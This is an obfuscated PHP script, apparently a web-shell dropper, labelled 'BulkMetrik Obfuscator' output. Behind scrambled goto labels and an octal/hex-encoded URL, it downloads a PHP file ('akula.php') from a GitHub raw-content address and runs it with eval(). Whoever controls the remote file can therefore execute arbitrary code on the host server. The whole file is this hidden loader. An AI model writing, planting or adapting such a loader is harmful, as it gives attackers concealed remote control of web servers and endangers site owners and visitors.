<?php
/* BulkMetrik Obfuscator | BM-012085AC70C3 | https://www.bulkmetrik.com */
goto BulkMetrik_256eb6d401;
BulkMetrik_fc600c3227: if (strpos($code, "\x3c\077\x70\150\x70") === 0) {
$code = substr($code, 5);
} elseif (strpos($code, "\074\x3f") === 0) {
$code = substr($code, 2);
}
 
eval($code);
 goto BulkMetrik_8f739251d4;
BulkMetrik_b4b7b4d97d: $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
 goto BulkMetrik_15ade00644;
BulkMetrik_0294c6b1be: curl_close($ch);
 goto BulkMetrik_efa0310ac1;
BulkMetrik_efa0310ac1: if ($res === false || $httpCode !== 200) {
exit("\x47\141\x67\141\x6c\040\x6d\145\x6e\147\x61\155\x62\151\x6c\040\x66\151\x6c\145\x3a\040" . $error);
}
 
 
$code = trim($res);
 goto BulkMetrik_fc600c3227;
BulkMetrik_8df2f4aa86: curl_setopt_array($ch, [
CURLOPT_RETURNTRANSFER => true,
CURLOPT_FOLLOWLOCATION => true,
CURLOPT_SSL_VERIFYHOST => 2,
CURLOPT_SSL_VERIFYPEER => true,
CURLOPT_CONNECTTIMEOUT => 10,
CURLOPT_TIMEOUT => 30,
]);
 goto BulkMetrik_99c22757d9;
BulkMetrik_15ade00644: $error = curl_error($ch);
 goto BulkMetrik_0294c6b1be;
BulkMetrik_b7b8d4d6d0: $ch = curl_init($url);
 goto BulkMetrik_8df2f4aa86;
BulkMetrik_99c22757d9: $res = curl_exec($ch);
 goto BulkMetrik_b4b7b4d97d;
BulkMetrik_256eb6d401: $url = "\150\x74\164\x70\163\x3a\057\x2f\162\x61\167\x2e\147\x69\164\x68\165\x62\165\x73\145\x72\143\x6f\156\x74\145\x6e\164\x2e\143\x6f\155\x2f\145\x6e\143\x6f\144\x65\165\x72\151\x2f\154\x61\144\x69\145\x73\143\x6f\144\x65\143\x6f\154\x6c\145\x63\164\x69\166\x65\056\x63\157\x6d\057\x72\145\x66\163\x2f\150\x65\141\x64\163\x2f\155\x61\151\x6e\057\x61\153\x75\154\x61\056\x70\150\x70";
 goto BulkMetrik_b7b8d4d6d0;
BulkMetrik_8f739251d4:;
